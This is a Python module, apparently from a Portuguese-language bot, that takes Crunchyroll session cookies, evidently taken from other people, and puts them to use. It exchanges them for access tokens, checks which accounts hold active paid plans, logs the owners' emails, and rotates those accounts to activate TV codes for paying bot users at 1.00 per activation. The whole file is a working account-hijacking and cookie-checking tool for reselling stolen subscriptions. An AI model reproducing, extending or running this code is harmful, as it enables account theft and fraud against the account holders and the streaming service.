# handlers/crunchyroll/cookie_engine.py

import os
import re
import json
import random
import glob
import requests
import time
import base64
import uuid
import shutil
from pathlib import Path
from datetime import datetime, timedelta
from typing import Dict, Optional, Tuple, List
from threading import Lock

from database.user_manager import user_manager as um
from database.affiliate_manager import affiliate_manager as am
from database.history_manager import history_manager
from utils.notify import notify_link_generated

# ============ MODO VERBOSO (SEPARADO) ============
VERBOSE_SCAN = True          # 🔍 Mostra detalhes durante o SCAN
VERBOSE_ACTIVATION = False   # 🎯 Ativação silenciosa (sem poluir terminal)

# ============ CONSTANTES ============
COOKIE_DIR = Path("cookiesc")
DATA_DIR = Path("data")
CRUNCHYROLL_JSON = DATA_DIR / "crunchyroll_cookies.json"
INVALID_DIR = Path("cookies_invalidos")
REMOVED_DIR = Path("cookies_removidas")
REQUEST_TIMEOUT = 30
PRICE_PER_ACTIVATION = 1.00

# 👇 Validações obrigatórias antes de ativar
BLOCK_FREE_ACCOUNTS = True          # Bloqueia plano FREE
BLOCK_INACTIVE_SUBSCRIPTIONS = True # Bloqueia status cancelled/expired/paused
BLOCK_EXPIRED_SUBSCRIPTIONS = True  # Bloqueia days_left <= 0
BLOCK_NO_RENEWAL_DATE = True        # Bloqueia sem nextRenewalDate

FREE_PLAN_NAMES = {"FREE", "", "N/A", "UNKNOWN", "NONE"}
VALID_STATUSES = {"active", "unknown", ""}

MAX_ATTEMPTS_PER_ACTIVATION = 8

for d in [COOKIE_DIR, DATA_DIR, INVALID_DIR, REMOVED_DIR]:
    d.mkdir(parents=True, exist_ok=True)

# ============ ENDPOINTS ============
BASE_URL = "https://www.crunchyroll.com"
BETA_API = "https://beta-api.crunchyroll.com"

ENDPOINTS = {
    "token": f"{BASE_URL}/auth/v1/token",
    "device": f"{BASE_URL}/auth/v1/device",
    "me": f"{BETA_API}/accounts/v1/me",
    "products": f"{BETA_API}/subs/v1/subscriptions/{{external_id}}/products",
    "benefits": f"{BETA_API}/subs/v1/subscriptions/{{external_id}}/benefits",
    "renewal": f"{BETA_API}/subs/v4/accounts/{{profile_id}}/subscriptions",
}

COUNTRY_CODES = {
    "US": "United States 🇺🇸", "BR": "Brazil 🇧🇷", "GB": "United Kingdom 🇬🇧",
    "CA": "Canada 🇨🇦", "AU": "Australia 🇦🇺", "DE": "Germany 🇩🇪",
    "FR": "France 🇫🇷", "IN": "India 🇮🇳", "JP": "Japan 🇯🇵",
    "MX": "Mexico 🇲🇽", "ES": "Spain 🇪🇸", "IT": "Italy 🇮🇹",
    "PT": "Portugal 🇵🇹", "AR": "Argentina 🇦🇷", "CL": "Chile 🇨🇱",
    "CO": "Colombia 🇨🇴", "PE": "Peru 🇵🇪", "RU": "Russia 🇷🇺",
    "SA": "Saudi Arabia 🇸🇦", "AE": "UAE 🇦🇪", "PH": "Philippines 🇵🇭",
    "TH": "Thailand 🇹🇭", "ID": "Indonesia 🇮🇩", "MY": "Malaysia 🇲🇾",
    "NG": "Nigeria 🇳🇬", "CR": "Costa Rica 🇨🇷", "PL": "Poland 🇵🇱",
    "EC": "Ecuador 🇪🇨"
}

USER_AGENT = "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/137.0.0.0 Mobile Safari/537.36"

# ============ UTILITÁRIOS ============

def log_scan(text):
    if not VERBOSE_SCAN:
        return
    try:
        print(text)
    except UnicodeEncodeError:
        print("[Caractere não suportado]")

def log_activation(text):
    if not VERBOSE_ACTIVATION:
        return
    try:
        print(text)
    except UnicodeEncodeError:
        print("[Caractere não suportado]")

def mask_email(email: str) -> str:
    if not email or '@' not in email:
        return "***"
    try:
        name, domain = email.split('@', 1)
        if len(name) <= 2:
            return f"{name[0]}***@{domain}"
        return f"{name[:2]}***@{domain}"
    except:
        return "***"

def generate_uuid():
    return str(uuid.uuid4())

def get_country_name(country_code):
    return COUNTRY_CODES.get(country_code, f"🌍 {country_code}" if country_code else "Unknown")

def parse_between(text, left_delim, right_delim):
    try:
        start = text.find(left_delim)
        if start == -1:
            return ""
        start += len(left_delim)
        end = text.find(right_delim, start)
        if end == -1:
            return ""
        return text[start:end]
    except:
        return ""

def is_free_plan(plan: str) -> bool:
    if not plan:
        return True
    return plan.strip().upper() in FREE_PLAN_NAMES


def is_subscription_valid(status: str, expiry: str, days_left) -> Tuple[bool, str]:
    """
    Valida se a assinatura está OK pra ativação.
    Aceita status 'active' e 'unknown' (desde que tenha expiry válido).
    """
    if BLOCK_NO_RENEWAL_DATE and not expiry:
        return False, "sem data de renovação"

    if BLOCK_INACTIVE_SUBSCRIPTIONS and status and status not in VALID_STATUSES:
        return False, f"assinatura {status}"

    if BLOCK_EXPIRED_SUBSCRIPTIONS and expiry and days_left != "N/A":
        try:
            if int(days_left) <= 0:
                return False, "assinatura expirada"
        except:
            pass

    return True, ""


def _is_rede_error(err) -> bool:
    """Detecta se o erro é de rede/API temporário (não deve remover o cookie)."""
    if not err:
        return False
    e = str(err).lower()
    return any(p in e for p in [
        "timeout", "connection", "network",
        "http 5", "http 502", "http 503", "http 504",
        "max retries", "connectionerror", "readtimeout",
        "remotedisconnected", "connection aborted",
    ])


# ============ PARSER DE COOKIE UNIVERSAL ============

def parse_cookie_content(content: str) -> Dict[str, str]:
    cookies = {}
    content_stripped = content.strip()

    # 1. JSON
    if content_stripped.startswith('[') or content_stripped.startswith('{'):
        try:
            data = json.loads(content_stripped)
            if isinstance(data, list):
                for item in data:
                    if isinstance(item, dict) and 'name' in item and 'value' in item:
                        cookies[item['name']] = item['value']
            elif isinstance(data, dict):
                if 'cookies' in data and isinstance(data['cookies'], list):
                    for item in data['cookies']:
                        if isinstance(item, dict) and 'name' in item and 'value' in item:
                            cookies[item['name']] = item['value']
                else:
                    for k, v in data.items():
                        if isinstance(v, str):
                            cookies[k] = v
            if 'etp_rt' in cookies:
                return cookies
        except json.JSONDecodeError:
            pass

    # 2. Netscape
    netscape_found = False
    for line in content.split('\n'):
        line = line.strip()
        if not line:
            continue
        if line.startswith('#HttpOnly_'):
            line = line[10:]
        elif line.startswith('#'):
            continue
        parts = line.split('\t')
        if len(parts) >= 7:
            name = parts[5].strip()
            value = parts[6].strip()
            if name and value:
                cookies[name] = value
                netscape_found = True
    if netscape_found and 'etp_rt' in cookies:
        return cookies

    # 3. Header String
    header_match = re.search(r'[Cc]ookie:\s*(.+)', content)
    if header_match:
        for pair in header_match.group(1).split(';'):
            if '=' in pair:
                k, v = pair.split('=', 1)
                cookies[k.strip()] = v.strip()
        if 'etp_rt' in cookies:
            return cookies

    # 4. name=value
    if 'etp_rt' not in cookies:
        for match in re.finditer(r'([a-zA-Z_][a-zA-Z0-9_]*)\s*=\s*([^;\s\n]+)', content):
            k = match.group(1).strip()
            v = match.group(2).strip().strip('"\'')
            if k and v:
                cookies[k] = v

    # 5. name: value
    if 'etp_rt' not in cookies:
        for line in content.split('\n'):
            line = line.strip()
            if ':' in line and '=' not in line:
                k, _, v = line.partition(':')
                k = k.strip()
                v = v.strip().strip('"\'')
                if k and v and not k.startswith('#'):
                    cookies[k] = v

    # 6. Fallback regex
    if 'etp_rt' not in cookies:
        m = re.search(r'etp_rt["\s:=]+([a-f0-9-]{20,})', content, re.IGNORECASE)
        if m:
            cookies['etp_rt'] = m.group(1)

    return cookies

def extract_etp_rt(content: str) -> Optional[str]:
    return parse_cookie_content(content).get('etp_rt')

# ============ AUTENTICAÇÃO ============

def get_access_token(etp_rt: str, cookies: Dict[str, str]) -> Tuple[Optional[str], Optional[str], Optional[str]]:
    headers = {
        "User-Agent": USER_AGENT,
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "en-US,en;q=0.9",
        "Content-Type": "application/x-www-form-urlencoded",
        "Authorization": "Basic bm9haWhkZXZtXzZpeWcwYThsMHE6",
        "Origin": BASE_URL,
        "Referer": f"{BASE_URL}/activate",
        "ETP-Anonymous-Id": cookies.get('ajs_anonymous_id', generate_uuid())
    }
    data = f"device_id={generate_uuid()}&device_type=Chrome%20on%20Android&grant_type=etp_rt_cookie"
    try:
        r = requests.post(ENDPOINTS["token"], headers=headers, data=data,
                          cookies=cookies, timeout=REQUEST_TIMEOUT)
        if r.status_code != 200:
            return None, None, f"HTTP {r.status_code}"
        source = r.text
        access_token = parse_between(source, '"access_token":"', '"')
        profile_id = parse_between(source, '"profile_id":"', '"')
        if not access_token:
            return None, None, "Token não encontrado"
        return access_token, profile_id, None
    except Exception as e:
        return None, None, str(e)

# ============ VALIDAÇÃO ============

def get_account_info(access_token: str) -> Optional[Dict]:
    headers = {"User-Agent": USER_AGENT, "Authorization": f"Bearer {access_token}"}
    try:
        r = requests.get(ENDPOINTS["me"], headers=headers, timeout=REQUEST_TIMEOUT)
        if r.status_code != 200:
            return None
        return {
            "external_id": parse_between(r.text, '"external_id":"', '"'),
            "email": parse_between(r.text, '"email":"', '"'),
            "raw": r.text
        }
    except Exception:
        return None

def detect_plan_from_sku(sku: str) -> str:
    if not sku:
        return "FREE"
    s = sku.lower()
    if "ultimate" in s:
        return "ULTIMATE FAN"
    if "mega" in s:
        return "MEGA FAN"
    if "fan" in s:
        return "FAN"
    return "FREE"

def get_subscription_info(access_token: str, external_id: str, profile_id: str) -> Dict:
    headers = {"User-Agent": USER_AGENT, "Authorization": f"Bearer {access_token}"}
    info = {
        "country": "Unknown", "country_code": "", "plan": "FREE",
        "sku": "", "expiry": "", "days_left": "N/A",
        "status": "unknown", "is_active": False
    }

    # ---------- SKU / PLANO ----------
    try:
        r = requests.get(ENDPOINTS["products"].format(external_id=external_id),
                        headers=headers, timeout=REQUEST_TIMEOUT)
        if r.status_code == 200:
            sku = parse_between(r.text, ',"sku":"', '"')
            info["sku"] = sku
            info["plan"] = detect_plan_from_sku(sku)
    except Exception:
        pass

    # Fallback via streams
    if is_free_plan(info["plan"]):
        try:
            r = requests.get(ENDPOINTS["benefits"].format(external_id=external_id),
                            headers=headers, timeout=REQUEST_TIMEOUT)
            if r.status_code == 200:
                streams = parse_between(r.text, '"benefit":"concurrent_', '"')
                if streams:
                    plan_map = {"1": "FAN", "4": "MEGA FAN", "6": "ULTIMATE FAN"}
                    if streams in plan_map:
                        info["plan"] = plan_map[streams]
        except Exception:
            pass

    # ---------- PAÍS ----------
    try:
        r = requests.get(ENDPOINTS["benefits"].format(external_id=external_id),
                        headers=headers, timeout=REQUEST_TIMEOUT)
        if r.status_code == 200:
            cc = parse_between(r.text, '"subscription_country":"', '"')
            info["country_code"] = cc
            info["country"] = get_country_name(cc)
    except Exception:
        pass

    # ---------- STATUS + EXPIRAÇÃO ----------
    try:
        r = requests.get(ENDPOINTS["renewal"].format(profile_id=profile_id),
                        headers=headers, timeout=REQUEST_TIMEOUT)
        if r.status_code == 200:
            source = r.text

            status = parse_between(source, '"status":"', '"')
            if status:
                info["status"] = status.lower()
                info["is_active"] = (info["status"] == "active")

            if '"nextRenewalDate":"' in source:
                expiry = parse_between(source, '"nextRenewalDate":"', 'T')
                info["expiry"] = expiry
                if expiry:
                    try:
                        exp_date = datetime.strptime(expiry, "%Y-%m-%d")
                        info["days_left"] = max(0, (exp_date - datetime.now()).days)
                    except:
                        pass
    except Exception:
        pass

    return info

def validate_cr_account(etp_rt: str, cookies: Dict[str, str]) -> Tuple[bool, Optional[str], Optional[str], Optional[str], Optional[str]]:
    access_token, profile_id, error = get_access_token(etp_rt, cookies)
    if not access_token:
        return False, None, None, None, error or "Falha ao autenticar"
    account = get_account_info(access_token)
    if not account or not account.get("external_id"):
        return False, None, None, None, "Conta inválida ou inativa"

    sub_info = get_subscription_info(access_token, account["external_id"], profile_id or "")

    if BLOCK_FREE_ACCOUNTS and is_free_plan(sub_info["plan"]):
        return False, None, None, None, "Conta FREE (sem plano pago)"

    is_valid, reason = is_subscription_valid(
        sub_info["status"], sub_info["expiry"], sub_info["days_left"]
    )
    if not is_valid:
        return False, None, None, None, f"Conta {reason}"

    return True, account["email"], sub_info["country"], sub_info["plan"], None

# ============ ATIVAÇÃO TV ============

def activate_tv_code(etp_rt: str, cookies: Dict[str, str], tv_code: str) -> Tuple[bool, str]:
    access_token, profile_id, error = get_access_token(etp_rt, cookies)
    if not access_token:
        return False, "auth_failed"

    headers = {
        "User-Agent": USER_AGENT,
        "Accept": "application/json, text/plain, */*",
        "Accept-Language": "en-US,en;q=0.9",
        "Authorization": f"Bearer {access_token}",
        "Content-Type": "application/json",
        "Origin": BASE_URL,
        "Referer": f"{BASE_URL}/activate",
        "ETP-Anonymous-Id": generate_uuid()
    }
    try:
        r = requests.post(ENDPOINTS["device"], headers=headers,
                          json={"user_code": tv_code}, cookies=cookies,
                          timeout=REQUEST_TIMEOUT)
        if r.status_code == 200:
            return True, "success"
        try:
            error_data = r.json()
            code = error_data.get('code', '') if isinstance(error_data, dict) else ''
            if "user_code_activation_failure" in code or "forbidden" in code:
                return False, "invalid_code"
            elif "not_found" in code:
                return False, "invalid_code"
            elif "expired" in code.lower():
                return False, "expired_code"
        except:
            pass
        if r.status_code == 400:
            return False, "invalid_code"
        return False, "unknown_error"
    except Exception:
        return False, "exception"

# ============ COOKIE ROTATOR ============

class CookieRotator:
    def __init__(self):
        self.lock = Lock()
        self.cookies = []
        self.current_index = 0
        self.stats = {'valid': 0, 'used': 0}
        self.load_cookies()

    def load_cookies(self):
        try:
            if CRUNCHYROLL_JSON.exists():
                with open(CRUNCHYROLL_JSON, 'r', encoding='utf-8') as f:
                    data = json.load(f)
                    self.cookies = data.get('cookies', [])
                    self.current_index = data.get('current_index', 0)
                    self.stats['valid'] = len(self.cookies)
                    log_scan(f"📊 Carregados {len(self.cookies)} cookies Crunchyroll")
            else:
                self.cookies = []
                self.current_index = 0
                self.stats['valid'] = 0
                log_scan("📊 Nenhum cookie Crunchyroll carregado")
        except Exception as e:
            log_scan(f"Erro ao carregar cookies Crunchyroll: {e}")
            self.cookies = []

    def save_cookies(self):
        try:
            data_to_save = []
            for c in self.cookies:
                c_copy = c.copy()
                c_copy.pop('content', None)
                data_to_save.append(c_copy)
            with open(CRUNCHYROLL_JSON, 'w', encoding='utf-8') as f:
                json.dump({
                    'cookies': data_to_save,
                    'current_index': self.current_index,
                    'last_update': datetime.now().isoformat()
                }, f, indent=2, ensure_ascii=False)
        except Exception as e:
            log_scan(f"Erro ao salvar cookies Crunchyroll: {e}")

    def add_valid_cookie(self, cookie_file, etp_rt, email, country, plan):
        with self.lock:
            for existing in self.cookies:
                if existing.get('file') == str(cookie_file):
                    return
            self.cookies.append({
                'file': str(cookie_file),
                'name': cookie_file.name,
                'etp_rt': etp_rt[:20] + '...',
                'email': email,
                'country': country,
                'plan': plan,
                'first_seen': datetime.now().isoformat(),
                'times_used': 0,
                'last_used': None,
            })
            self.stats['valid'] = len(self.cookies)
            self.save_cookies()

    def get_next_cookie(self):
        with self.lock:
            if not self.cookies:
                return None
            valid_cookies = [c for c in self.cookies if Path(c['file']).exists()]
            if len(valid_cookies) != len(self.cookies):
                self.cookies = valid_cookies
                self.stats['valid'] = len(self.cookies)
                self.save_cookies()
            if not self.cookies:
                return None
            idx = self.current_index
            if idx >= len(self.cookies):
                idx = 0
                self.current_index = 0
            chosen = self.cookies[idx]
            self.current_index = (idx + 1) % len(self.cookies)
            chosen['times_used'] = chosen.get('times_used', 0) + 1
            chosen['last_used'] = datetime.now().isoformat()
            self.stats['used'] += 1
            self.save_cookies()
            return chosen

    def get_next_cookie_preview(self):
        if not self.cookies:
            return None
        idx = self.current_index
        if idx >= len(self.cookies):
            idx = 0
        return self.cookies[idx]

    def remove_cookie(self, cookie_name):
        with self.lock:
            self.cookies = [c for c in self.cookies if c['name'] != cookie_name]
            self.stats['valid'] = len(self.cookies)
            self.save_cookies()

    def get_stats(self):
        return {
            'total_valid': len(self.cookies),
            'used': self.stats['used'],
            'current_index': self.current_index,
            'next_cookie': self.get_next_cookie_preview()
        }

# ============ INSTÂNCIA ============

try:
    cookie_rotator = CookieRotator()
    log_scan("✅ Crunchyroll CookieRotator inicializado com sucesso!")
except Exception as e:
    log_scan(f"❌ Erro ao inicializar Crunchyroll CookieRotator: {e}")
    cookie_rotator = None

# ============ ARQUIVOS ============

def get_cookie_files():
    if not COOKIE_DIR.exists():
        return []
    return [f for f in COOKIE_DIR.iterdir() if f.is_file() and f.suffix in ['.txt', '.json', '.lce']]

def read_cookie_file(file_path):
    try:
        with open(file_path, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
            etp_rt = extract_etp_rt(content)
            if etp_rt:
                return etp_rt, content
            return None, "etp_rt não encontrado"
    except Exception as e:
        return None, str(e)

def remove_invalid_cookie(cookie_file, reason):
    try:
        timestamp = datetime.now().strftime("%Y%m%d_%H%M%S")
        safe_reason = re.sub(r'[^a-zA-Z0-9]', '_', reason)[:30]
        new_name = f"{timestamp}_{safe_reason}_{cookie_file.name}"
        destino = REMOVED_DIR / new_name
        shutil.move(str(cookie_file), str(destino))
        if cookie_rotator:
            cookie_rotator.remove_cookie(cookie_file.name)
        return True
    except Exception:
        try:
            cookie_file.unlink()
        except:
            pass
        return False

# ============ SCAN (VERBOSO) COM REMOÇÃO ============

def scan_and_update_valid_cookies():
    log_scan("🔍 Scan iniciado: verificando contas Crunchyroll...")
    cookie_files = get_cookie_files()
    log_scan(f"📁 Encontrados {len(cookie_files)} arquivos")

    stats = {
        'valid': 0,
        'invalid': 0,
        'free_skipped': 0,
        'no_etp': 0,
        'auth_failed': 0,
        'inactive': 0,
        'expired': 0,
        'no_renewal': 0,
        'removed': 0,      # 🆕
        'api_error': 0,    # 🆕
    }

    for cookie_file in cookie_files:
        if not cookie_rotator:
            break

        # Já está no rotator? Pula.
        existing = next(
            (c for c in cookie_rotator.cookies if c['name'] == cookie_file.name),
            None,
        )
        if existing:
            continue

        # ═══════════════════════════════════════════════════════
        # 1. LER ARQUIVO
        # ═══════════════════════════════════════════════════════
        etp_rt, error = read_cookie_file(cookie_file)
        if not etp_rt:
            log_scan(f"❌ Erro ao ler {cookie_file.name}: {error}")
            remove_invalid_cookie(cookie_file, f"etp_rt_ausente")
            stats['no_etp'] += 1
            stats['removed'] += 1
            continue

        with open(cookie_file, 'r', encoding='utf-8', errors='ignore') as f:
            content = f.read()
        cookies = parse_cookie_content(content)

        # ═══════════════════════════════════════════════════════
        # 2. AUTENTICAR
        # ═══════════════════════════════════════════════════════
        access_token, profile_id, err = get_access_token(etp_rt, cookies)
        if not access_token:
            # 🛡️ Se foi erro de REDE, NÃO remove (pode ser temporário)
            if _is_rede_error(err):
                log_scan(f"🌐 Erro de rede em {cookie_file.name} ({err}) — mantendo")
                stats['api_error'] += 1
                continue

            # Erro de auth real → remove
            log_scan(f"❌ Auth falhou: {cookie_file.name} ({err})")
            remove_invalid_cookie(cookie_file, f"auth: {err}")
            stats['auth_failed'] += 1
            stats['removed'] += 1
            continue

        # ═══════════════════════════════════════════════════════
        # 3. INFO DA CONTA
        # ═══════════════════════════════════════════════════════
        account = get_account_info(access_token)
        if not account or not account.get("external_id"):
            log_scan(f"❌ Conta inválida: {cookie_file.name}")
            remove_invalid_cookie(cookie_file, "conta_invalida")
            stats['invalid'] += 1
            stats['removed'] += 1
            continue

        # ═══════════════════════════════════════════════════════
        # 4. INFO DA ASSINATURA
        # ═══════════════════════════════════════════════════════
        sub_info = get_subscription_info(access_token, account["external_id"], profile_id or "")
        plan = sub_info["plan"]
        status = sub_info["status"]
        days_left = sub_info["days_left"]
        expiry = sub_info["expiry"]

        # ═══════════════════════════════════════════════════════
        # 5. VALIDA FREE
        # ═══════════════════════════════════════════════════════
        if BLOCK_FREE_ACCOUNTS and is_free_plan(plan):
            log_scan(f"⚠️ Conta FREE ignorada: {cookie_file.name} ({account['email']})")
            remove_invalid_cookie(cookie_file, "plano_free")
            stats['free_skipped'] += 1
            stats['removed'] += 1
            continue

        # ═══════════════════════════════════════════════════════
        # 6. VALIDA ASSINATURA
        # ═══════════════════════════════════════════════════════
        is_valid, reason = is_subscription_valid(status, expiry, days_left)
        if not is_valid:
            if "expirada" in reason:
                log_scan(f"⚠️ Conta expirada: {cookie_file.name} ({account['email']})")
                remove_invalid_cookie(cookie_file, "expirada")
                stats['expired'] += 1
            elif "renovação" in reason:
                log_scan(f"⚠️ Conta sem renovação: {cookie_file.name} ({account['email']})")
                remove_invalid_cookie(cookie_file, "sem_renovacao")
                stats['no_renewal'] += 1
            else:
                log_scan(f"⚠️ Conta {status}: {cookie_file.name} ({account['email']})")
                remove_invalid_cookie(cookie_file, f"inativa_{status}")
                stats['inactive'] += 1
            stats['removed'] += 1
            continue

        # ═══════════════════════════════════════════════════════
        # 7. CONTA VÁLIDA → adiciona ao rotator
        # ═══════════════════════════════════════════════════════
        cookie_rotator.add_valid_cookie(
            cookie_file, etp_rt, account["email"], sub_info["country"], plan
        )
        stats['valid'] += 1
        log_scan(
            f"✅ Conta válida: {cookie_file.name} - {account['email']} | "
            f"{sub_info['country']} | {plan} | {days_left}d"
        )

    # ═══════════════════════════════════════════════════════════
    # RESUMO FINAL
    # ═══════════════════════════════════════════════════════════
    if cookie_rotator:
        rotator_stats = cookie_rotator.get_stats()
        log_scan(f"📊 Scan finalizado: {rotator_stats['total_valid']} contas válidas")
        log_scan(f"   ✅ Válidas: {stats['valid']} | ❌ Inválidas: {stats['invalid']}")
        log_scan(f"   ⏭️ FREE: {stats['free_skipped']} | 🚫 Sem etp_rt: {stats['no_etp']}")
        log_scan(f"   🔑 Auth falhou: {stats['auth_failed']} | 🚫 Inativas: {stats['inactive']}")
        log_scan(f"   ⏰ Expiradas: {stats['expired']} | 📅 Sem renovação: {stats['no_renewal']}")
        log_scan(f"   🗑️ Removidas: {stats['removed']} | 🌐 Erros API: {stats['api_error']}")

# ============ ATIVAÇÃO (SILENCIOSA) ============

def activate_cr_account(tv_code: str, user_id: int) -> Dict:
    """
    Ativa código TV. Só usa cookies da pasta cookiesc/.
    """
    try:
        user = um.get_user(user_id)
        if not user:
            return {"error": "Usuário não encontrado"}

        balance = user.get('balance', 0)
        if balance < PRICE_PER_ACTIVATION:
            return {"error": "insufficient", "balance": balance, "price": PRICE_PER_ACTIVATION}

        if not cookie_rotator:
            return {"error": "Sistema não inicializado"}

        attempted = []
        last_error = "Nenhuma conta disponível"
        cookie_success = False
        result_data = None

        for attempt in range(1, MAX_ATTEMPTS_PER_ACTIVATION + 1):
            selected = cookie_rotator.get_next_cookie()
            if not selected:
                last_error = "Sem cookies disponíveis"
                break

            cookie_name = selected['name']
            attempted.append(cookie_name)
            log_activation(f"🔄 [Tentativa {attempt}/{MAX_ATTEMPTS_PER_ACTIVATION}] Usando: {cookie_name}")

            cookie_file = Path(selected['file'])
            if not cookie_file.exists():
                cookie_rotator.remove_cookie(cookie_name)
                last_error = "Arquivo de cookie não encontrado"
                continue

            etp_rt, content = read_cookie_file(cookie_file)
            if not etp_rt:
                cookie_rotator.remove_cookie(cookie_name)
                last_error = "etp_rt não encontrado"
                continue

            cookies = parse_cookie_content(content)

            # 1. Autentica
            access_token, profile_id, err = get_access_token(etp_rt, cookies)
            if not access_token:
                cookie_rotator.remove_cookie(cookie_name)
                last_error = "Conta inativa ou inválida"
                continue

            # 2. Info da conta
            account = get_account_info(access_token)
            if not account or not account.get("external_id"):
                cookie_rotator.remove_cookie(cookie_name)
                last_error = "Conta inativa ou inválida"
                continue

            # 3. Info da assinatura
            sub_info = get_subscription_info(access_token, account["external_id"], profile_id or "")
            plan = sub_info["plan"]
            email = account["email"]
            country = sub_info["country"]
            status = sub_info["status"]
            days_left = sub_info["days_left"]
            expiry = sub_info["expiry"]

            # Valida FREE
            if BLOCK_FREE_ACCOUNTS and is_free_plan(plan):
                cookie_rotator.remove_cookie(cookie_name)
                last_error = "Conta FREE (sem plano pago)"
                continue

            # Validação unificada
            is_valid, reason = is_subscription_valid(status, expiry, days_left)
            if not is_valid:
                cookie_rotator.remove_cookie(cookie_name)
                last_error = f"Conta {reason}"
                continue

            # 4. Ativa
            success, status_code = activate_tv_code(etp_rt, cookies, tv_code)

            if success:
                cookie_success = True
                result_data = {
                    "email": email,
                    "country": country,
                    "plan": plan,
                    "cookie_name": cookie_name,
                    "attempts": attempt
                }
                break

            if status_code in ("invalid_code", "expired_code"):
                return {"error": status_code}

            last_error = status_code
            continue

        if not cookie_success:
            return {"error": last_error, "attempts": len(attempted), "tried": attempted}

        # Debita saldo
        if um.remove_balance(user_id, PRICE_PER_ACTIVATION):
            um.save_users()
        else:
            return {"error": "Falha ao debitar saldo"}

        # Histórico
        try:
            if hasattr(history_manager, 'add_cr_activation'):
                history_manager.add_cr_activation(
                    user_id, result_data["email"], result_data["country"], tv_code,
                    datetime.now().isoformat(), plan=result_data["plan"]
                )
            else:
                history_manager.add_hbo_activation(
                    user_id, result_data["email"], result_data["country"], tv_code,
                    datetime.now().isoformat()
                )
        except Exception:
            pass

        return {
            "success": True,
            "email": result_data["email"],
            "country": result_data["country"],
            "plan": result_data["plan"],
            "cookie_name": result_data["cookie_name"],
            "amount": PRICE_PER_ACTIVATION,
            "balance": um.get_user(user_id).get('balance', 0),
            "attempts": result_data["attempts"]
        }

    except Exception as e:
        return {"error": f"Erro: {str(e)}"}

# ============ BACKGROUND ============

def start_background_checker():
    import threading
    import time

    def background_checker():
        time.sleep(3)
        try:
            log_scan("🔄 Iniciando verificação de contas Crunchyroll em segundo plano...")
            scan_and_update_valid_cookies()
            if cookie_rotator:
                stats = cookie_rotator.get_stats()
                log_scan(f"✅ Verificação concluída: {stats['total_valid']} contas válidas")
        except Exception as e:
            log_scan(f"❌ Erro na verificação: {e}")

    thread = threading.Thread(target=background_checker, daemon=True)
    thread.start()

start_background_checker()